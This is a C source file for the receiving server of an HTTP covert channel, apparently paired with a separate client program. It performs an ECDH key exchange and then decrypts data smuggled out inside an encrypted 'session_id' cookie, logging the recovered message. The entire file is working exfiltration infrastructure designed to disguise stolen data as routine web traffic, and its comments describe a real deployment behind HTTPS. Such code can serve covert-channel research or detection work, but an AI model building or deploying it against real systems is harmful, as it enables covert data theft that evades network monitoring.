/*
 * Covert channel receiver for the storage channel (covert_client_v2).
 *
 * Minimal single-client HTTP server that completes the ECDH handshake and
 * decrypts the exfiltrated payload hidden in the Cookie header.
 *
 * Build: gcc covert_server.c -o covert_server -lssl -lcrypto
 * Run:   ./covert_server 8099
 * Then:  ./covert_client_v2 http://127.0.0.1:8099/handshake \
 *                           http://127.0.0.1:8099/data "TopSecretMessage"
 *
 * Loopback / lab use only. It speaks plain HTTP so it can be tested without a
 * TLS certificate; in a real deployment this would sit behind HTTPS on 443.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <time.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <openssl/evp.h>
#include <openssl/pem.h>
#include <openssl/bio.h>

#define AES_KEY_LEN 32
#define AES_IV_LEN 12
#define AES_TAG_LEN 16

// Shared key derived during the handshake; reused for the following /data request.
static unsigned char g_shared_key[AES_KEY_LEN];
static int g_have_key = 0;
static struct timespec g_handshake_time;  // set when the handshake completes

// --- ECDH ---
static EVP_PKEY *generate_ec_keypair(char **pub_pem_out) {
    EVP_PKEY_CTX *ctx = EVP_PKEY_CTX_new_id(EVP_PKEY_EC, NULL);
    EVP_PKEY *pkey = NULL;
    EVP_PKEY_keygen_init(ctx);
    EVP_PKEY_CTX_set_ec_paramgen_curve_nid(ctx, NID_X9_62_prime256v1);
    EVP_PKEY_keygen(ctx, &pkey);

    BIO *bio = BIO_new(BIO_s_mem());
    PEM_write_bio_PUBKEY(bio, pkey);
    char *p;
    long n = BIO_get_mem_data(bio, &p);
    *pub_pem_out = strndup(p, n);
    BIO_free(bio);
    EVP_PKEY_CTX_free(ctx);
    return pkey;
}

static int derive_shared_secret(EVP_PKEY *my_priv, EVP_PKEY *peer_pub, unsigned char *secret) {
    EVP_PKEY_CTX *ctx = EVP_PKEY_CTX_new(my_priv, NULL);
    if (!ctx || EVP_PKEY_derive_init(ctx) <= 0 ||
        EVP_PKEY_derive_set_peer(ctx, peer_pub) <= 0) return -1;
    size_t len = AES_KEY_LEN;
    int rc = EVP_PKEY_derive(ctx, secret, &len);
    EVP_PKEY_CTX_free(ctx);
    return rc <= 0 ? -1 : 0;
}

// --- helpers ---
static int base64_decode(const char *in, unsigned char *out, int out_cap) {
    BIO *b64 = BIO_new(BIO_f_base64());
    BIO_set_flags(b64, BIO_FLAGS_BASE64_NO_NL);
    BIO *bio = BIO_new_mem_buf(in, -1);
    bio = BIO_push(b64, bio);
    int n = BIO_read(bio, out, out_cap);
    BIO_free_all(bio);
    return n;
}

static int gcm_decrypt(unsigned char *ct, int ct_len, unsigned char *tag,
                       unsigned char *iv, unsigned char *key, unsigned char *out) {
    EVP_CIPHER_CTX *ctx = EVP_CIPHER_CTX_new();
    int len, pt_len;
    EVP_DecryptInit_ex(ctx, EVP_aes_256_gcm(), NULL, key, iv);
    EVP_DecryptUpdate(ctx, out, &len, ct, ct_len);
    pt_len = len;
    EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_GCM_SET_TAG, AES_TAG_LEN, tag);
    int ok = EVP_DecryptFinal_ex(ctx, out + len, &len);
    EVP_CIPHER_CTX_free(ctx);
    return ok <= 0 ? -1 : pt_len + len;
}

static void send_response(int fd, const char *body, int body_len) {
    char header[256];
    int h = snprintf(header, sizeof(header),
                     "HTTP/1.1 200 OK\r\nContent-Length: %d\r\n"
                     "Connection: close\r\n\r\n", body_len);
    write(fd, header, h);
    if (body_len > 0) write(fd, body, body_len);
}

// Read the full request (headers, plus Content-Length body for POST) into buf.
static int read_request(int fd, char *buf, int cap) {
    int total = 0, header_end = -1;
    while (total < cap - 1) {
        int n = read(fd, buf + total, cap - 1 - total);
        if (n <= 0) break;
        total += n;
        buf[total] = '\0';
        char *p = strstr(buf, "\r\n\r\n");
        if (p) {
            header_end = (int)(p - buf) + 4;
            char *cl = strcasestr(buf, "Content-Length:");
            int want = cl ? atoi(cl + 15) : 0;
            if (total - header_end >= want) break;  // have the whole body
        }
    }
    (void)header_end;
    return total;
}

int main(int argc, char *argv[]) {
    setvbuf(stdout, NULL, _IONBF, 0);  // print each event immediately
    int port = (argc > 1) ? atoi(argv[1]) : 8099;

    char *server_pub_pem = NULL;
    EVP_PKEY *server_priv = generate_ec_keypair(&server_pub_pem);

    int srv = socket(AF_INET, SOCK_STREAM, 0);
    int yes = 1;
    setsockopt(srv, SOL_SOCKET, SO_REUSEADDR, &yes, sizeof(yes));
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    addr.sin_port = htons(port);
    if (bind(srv, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        perror("bind"); return 1;
    }
    listen(srv, 4);
    printf("[*] Covert receiver listening on 127.0.0.1:%d\n", port);
    printf("    POST /handshake  -> ECDH key exchange\n");
    printf("    GET  /data       -> decrypt the cookie payload\n\n");

    char buf[16384];
    for (;;) {
        int c = accept(srv, NULL, NULL);
        if (c < 0) continue;
        int total = read_request(c, buf, sizeof(buf));
        if (total <= 0) { close(c); continue; }

        if (strncmp(buf, "POST /handshake", 15) == 0) {
            char *body = strstr(buf, "\r\n\r\n");
            if (body) {
                body += 4;
                BIO *bio = BIO_new_mem_buf(body, -1);
                EVP_PKEY *client_pub = PEM_read_bio_PUBKEY(bio, NULL, NULL, NULL);
                BIO_free(bio);
                if (client_pub &&
                    derive_shared_secret(server_priv, client_pub, g_shared_key) == 0) {
                    g_have_key = 1;
                    clock_gettime(CLOCK_MONOTONIC, &g_handshake_time);
                    printf("[+] Handshake complete. Shared key established.\n");
                } else {
                    printf("[!] Handshake failed to parse client key.\n");
                }
                if (client_pub) EVP_PKEY_free(client_pub);
            }
            send_response(c, server_pub_pem, (int)strlen(server_pub_pem));

        } else if (strncmp(buf, "GET /data", 9) == 0) {
            char *ck = strcasestr(buf, "Cookie:");
            char *sid = ck ? strstr(ck, "session_id=") : NULL;
            if (!g_have_key) {
                printf("[!] /data before a handshake; no key.\n");
            } else if (sid) {
                sid += strlen("session_id=");
                char b64[8192];
                int i = 0;
                while (sid[i] && sid[i] != '\r' && sid[i] != '\n' &&
                       sid[i] != ';' && i < (int)sizeof(b64) - 1) {
                    b64[i] = sid[i]; i++;
                }
                b64[i] = '\0';

                unsigned char raw[8192];
                int raw_len = base64_decode(b64, raw, sizeof(raw));
                if (raw_len > AES_IV_LEN + AES_TAG_LEN) {
                    unsigned char *iv = raw;
                    unsigned char *tag = raw + AES_IV_LEN;
                    unsigned char *ct = raw + AES_IV_LEN + AES_TAG_LEN;
                    int ct_len = raw_len - AES_IV_LEN - AES_TAG_LEN;
                    unsigned char pt[8192] = {0};
                    int pt_len = gcm_decrypt(ct, ct_len, tag, iv, g_shared_key, pt);

                    struct timespec t_now;
                    clock_gettime(CLOCK_MONOTONIC, &t_now);
                    double since_hs =
                        (t_now.tv_sec - g_handshake_time.tv_sec) * 1000.0 +
                        (t_now.tv_nsec - g_handshake_time.tv_nsec) / 1e6;

                    printf("[+] Channel:              STORAGE (HTTP Cookie exfiltration)\n");
                    printf("[+] Encryption:           AES-256-GCM over ECDH (P-256)\n");
                    printf("[+] Encoded payload:      %d bytes (base64)\n", i);
                    printf("[+] Wire payload:         %d bytes (IV+TAG+ciphertext)\n", raw_len);
                    printf("[+] Time since handshake: %.2f ms\n", since_hs);
                    if (pt_len >= 0) {
                        pt[pt_len] = '\0';
                        printf("[+] Plaintext size:       %d bytes\n", pt_len);
                        printf("[+] Recovered covert message: \"%s\"\n", pt);
                    } else {
                        printf("[!] Decryption/integrity check failed.\n");
                    }
                } else {
                    printf("[!] Cookie payload too short.\n");
                }
            } else {
                printf("[!] /data request had no session_id cookie.\n");
            }
            send_response(c, "OK", 2);

        } else {
            send_response(c, "OK", 2);
        }
        close(c);
    }
    return 0;
}
